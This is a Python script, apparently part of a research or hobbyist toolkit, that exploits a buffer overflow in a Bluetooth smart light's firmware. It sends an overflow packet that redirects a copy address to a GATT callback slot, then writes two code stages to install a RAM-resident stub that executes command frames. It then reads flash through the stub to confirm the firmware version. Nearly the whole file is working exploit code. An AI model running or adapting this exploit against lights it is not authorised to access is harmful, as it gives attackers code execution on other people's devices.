#!/usr/bin/env python3
"""Install the resident stub on the light and check that it answers.

Three writes on one connection, a quarter of a second apart (the fragment
numbers must increase):

  W1    the overflow (55 bytes): points the decoder's copy address at the
         GATT callback slot (0x3F9284 in firmware 1.5.21)
  ARM   fragment 1 + stage 1 (92 bytes): the callback slot and the code
         that follows it
  LOAD  fragment 2 + command 6 + stage 2 (120 bytes)

From then on every write goes to the stub (see stub.S): a genuine request
is forwarded to the stock handler and answered, and a command frame is
executed.

The stub lives in RAM only. A power cycle removes it. This script changes
nothing on the flash.

The overflow reaches the copy address only if two memory blocks happen to
be neighbours, which is decided when the light first receives a Bluetooth
packet after power-up. If they are not, the writes are acknowledged and
nothing else happens. Power-cycle the light and run this again.

The address of the callback slot and the program images belong to one
firmware. Name the firmware the light runs with --firmware. Once the stub
answers, the script reads sums of blocks of the program area and compares
them with public flash dumps of that firmware, which shows that the light
runs it.
"""

import argparse
import asyncio
import struct

from bleak import BleakClient

import firmwares
from bk_ble import (FINGERPRINT_STEP, InstallFailed, Light, NOTIFY_UUID, CMD_LOAD, Session, check_firmware,
                   overflow_packet)


async def run(address, firmware):
    stage1 = firmware.stage("stage1")
    stage2 = firmware.stage("stage2")
    async with BleakClient(address, timeout=15) as client:
        light = Light(client, firmware)
        await client.start_notify(NOTIFY_UUID, lambda _s, d: light.notifications.append(bytes(d)))
        stage = "overflow write"
        try:
            await light.write(overflow_packet(firmware.target))
            await asyncio.sleep(0.25)
            stage = "stage 1 write"
            await light.write(b"\x01" + stage1)
            await asyncio.sleep(0.25)
            stage = "stage 2 write"
            await light.write(b"\x02" + b"\x00" * 4 + struct.pack("<I", CMD_LOAD) + stage2)
            await asyncio.sleep(0.25)
        except Exception as exc:
            print(f"{stage}: {type(exc).__name__}: {str(exc)[:70]}")
            print("The stub is not installed on this boot. Power-cycle the light and run this again.")
            return 2
        print("stub installed")
        try:
            if await light.readmem(firmware.test_sector, 5) != b"\xff" * 20:
                raise RuntimeError("a flash read did not come back through a reply")
            await light.reply()
        except Exception as exc:
            print(f"the stub does not answer ({type(exc).__name__}: {exc})")
            print("The stub is not active on this boot. Power-cycle the light and run this again.")
            return 1
        print("the stub answers: a flash read came back through a normal reply")
    session = Session(address, firmware)
    try:
        bad = await check_firmware(session)
    except InstallFailed as exc:
        print(f"FAILED: {exc}; {session.connections} connections, {session.writes} writes", flush=True)
        return 1
    finally:
        await session.close()
    checked = firmware.blocks_checked(FINGERPRINT_STEP)
    if bad:
        print(f"The light does not run firmware {firmware.version}: {len(bad)} of {checked} "
              "sampled blocks of the program area differ from public dumps of that firmware.")
        print("Nothing has been changed. Power-cycle the light and run this again with the right --firmware.")
        return 3
    print(f"the light runs firmware {firmware.version}: all {checked} sampled blocks of the "
          "program area match public dumps of that firmware")
    return 0


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("address", help="Bluetooth address of the light, e.g. AA:BB:CC:DD:EE:FF")
    firmwares.add_argument(parser)
    args = parser.parse_args()
    firmware = firmwares.load(args.firmware)
    if firmware.notice:
        print(firmware.notice, flush=True)
    return asyncio.run(run(args.address, firmware))


if __name__ == "__main__":
    raise SystemExit(main())
